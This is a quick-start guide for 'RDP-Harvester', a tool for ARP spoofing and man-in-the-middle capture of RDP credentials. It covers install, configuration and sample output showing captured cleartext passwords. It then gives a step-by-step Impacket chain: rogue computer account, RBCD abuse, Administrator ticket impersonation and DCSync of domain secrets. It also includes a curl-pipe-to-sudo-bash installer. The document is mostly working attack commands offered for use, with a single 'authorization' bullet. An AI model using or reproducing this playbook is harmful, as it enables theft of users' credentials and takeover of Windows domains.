# Quick Start Guide

Get RDP-Harvester up and running in 5 minutes.

## Prerequisites

- Kali Linux or Ubuntu 20.04+ 
- Root/sudo access
- Network positioning for MITM attacks
- **Authorization** from target organization

## Installation

### Option 1: One-Line Install (Recommended)

```bash
curl -sSL https://raw.githubusercontent.com/javalogicuser/rdp-harvester/main/install.sh | sudo bash
```

### Option 2: Manual Install

```bash
git clone https://github.com/javalogicuser/rdp-harvester.git
cd rdp-harvester
sudo chmod +x install.sh
sudo ./install.sh
```

## Configuration

### Step 1: Add Targets

```bash
# Edit targets file
nano /opt/rdp-harvest/config/targets.txt

# Add your networks (one per line):
192.168.2.0/24
192.168.3.0/24
10.10.10.0/24
```

### Step 2: Configure Settings

```bash
# Edit configuration
nano /opt/rdp-harvest/config/harvest.conf

# Update these values:
INTERFACE="eth0"                # Your network interface
DC_IP="192.168.2.135"          # Domain Controller IP
DOMAIN="example.local"          # Target domain name
AUTO_EXPLOIT=false              # Manual mode (recommended first run)
```

**Find your interface:**
```bash
ip link show
# Look for: eth0, ens33, wlan0, etc.
```

## First Run

### Terminal 1: Start Harvester

```bash
sudo rdp-harvest
```

Expected output:
```
=========================================
RDP Credential Harvester
=========================================

[*] Reading targets from: /opt/rdp-harvest/config/targets.txt
[✓] Loaded 3 target(s)

[*] Starting Bettercap on interface: eth0
[✓] Bettercap running (PID: 12345)

[✓] Harvester running
[*] Press Ctrl+C to stop
```

### Terminal 2: Monitor Dashboard

```bash
rdp-dashboard
```

Shows real-time statistics:
- PCAPs captured
- Credentials found
- System status

### Terminal 3: Watch for Credentials (Optional)

```bash
watch -n 5 'cat /opt/rdp-harvest/credentials/CRITICAL_FINDINGS.txt 2>/dev/null || echo "No credentials yet..."'
```

## What to Expect

### First 5 Minutes
- Bettercap starts ARP spoofing
- PCAP files created in `/opt/rdp-harvest/pcaps/`
- Analysis loop starts (checks every 5 min)

### When RDP Traffic Detected
```
[14:25:10] Processing: rdp_20250212_142330.pcap
[14:25:11] Extracting credentials from: rdp_20250212_142330.pcap
[14:25:12] Extracted 2 RDP authentication(s)
[14:25:12]   192.168.2.100 -> 192.168.2.135 : DOMAIN\jsmith
[14:25:12]   192.168.2.101 -> 192.168.2.135 : DOMAIN\mjones
[14:25:13] Testing: DOMAIN\jsmith
[14:25:43] Testing: DOMAIN\mjones
[14:26:13] VALID CREDENTIALS: DOMAIN\mjones:February2025!
```

### Valid Credentials Found
```
[✓] VALID CREDENTIALS: DOMAIN\mjones:February2025!

Saved to:
/opt/rdp-harvest/credentials/CRITICAL_FINDINGS.txt
/opt/rdp-harvest/credentials/valid_creds_20250212_142613.txt
```

## View Results

```bash
# View all captured credentials
cat /opt/rdp-harvest/credentials/CRITICAL_FINDINGS.txt

# Example output:
[2025-02-12 14:26:13] DOMAIN\mjones:February2025!
[2025-02-12 15:32:45] DOMAIN\admin:Welcome2025!
```

## Manual Exploitation

Once you have valid credentials:

```bash
# 1. Create computer account
addcomputer.py -computer-name 'EVILPC$' -computer-pass 'Pass123!' \
    -dc-ip 192.168.2.135 DOMAIN/mjones:February2025!

# 2. Configure RBCD
rbcd.py -delegate-from 'EVILPC$' -delegate-to 'DC02$' \
    -action write -dc-ip 192.168.2.135 DOMAIN/mjones:February2025!

# 3. Request Administrator ticket  
getST.py -spn cifs/DC02.DOMAIN -impersonate Administrator \
    -dc-ip 192.168.2.135 DOMAIN/EVILPC$:Pass123!

# 4. DCSync
export KRB5CCNAME=Administrator.ccache
secretsdump.py -k -no-pass DOMAIN/Administrator@DC02.DOMAIN
```

## Stopping

```bash
# In terminal running rdp-harvest:
Ctrl+C

# Or from another terminal:
sudo pkill -f rdp-harvest
```

## Cleanup

```bash
# Clean old files
rdp-cleanup

# View logs
tail -f /opt/rdp-harvest/logs/harvest_$(date +%Y%m%d).log
```

## Troubleshooting

### Bettercap won't start

```bash
# Check interface exists
ip link show eth0

# Check permissions
sudo -v

# View logs
cat /opt/rdp-harvest/logs/bettercap.log
```

### No credentials captured

```bash
# Verify RDP traffic exists on network
sudo tcpdump -i eth0 -c 10 'tcp port 3389'

# Check targets file is correct
cat /opt/rdp-harvest/config/targets.txt

# Wait longer - needs actual RDP connections
# Try during business hours when people login
```

### Storage filling up

```bash
# Check space
df -h /opt/rdp-harvest

# Manual cleanup
rm /opt/rdp-harvest/pcaps/*.pcap.gz

# Or run cleanup
rdp-cleanup
```

## Next Steps

- Read [Full Documentation](../docs/USAGE.md)
- Review [Configuration Options](../docs/CONFIGURATION.md)
- Learn [Manual Exploitation](../docs/EXPLOITATION.md)
- Check [Troubleshooting Guide](../docs/TROUBLESHOOTING.md)

## Quick Reference

```bash
# Commands
rdp-harvest      # Start harvesting
rdp-targets      # Manage targets
rdp-dashboard    # Monitor status
rdp-cleanup      # Clean old files

# Files
/opt/rdp-harvest/config/targets.txt           # Target list
/opt/rdp-harvest/config/harvest.conf          # Configuration
/opt/rdp-harvest/credentials/CRITICAL_FINDINGS.txt  # Valid creds
/opt/rdp-harvest/logs/harvest_*.log          # Logs

# Monitoring
tail -f /opt/rdp-harvest/logs/harvest_$(date +%Y%m%d).log
watch -n 5 cat /opt/rdp-harvest/credentials/CRITICAL_FINDINGS.txt
```

## Support

- Issues: [GitHub Issues](https://github.com/javalogicuser/rdp-harvester/issues)
- Docs: [Documentation](../README.md)
- Security: [Security Policy](../SECURITY.md)
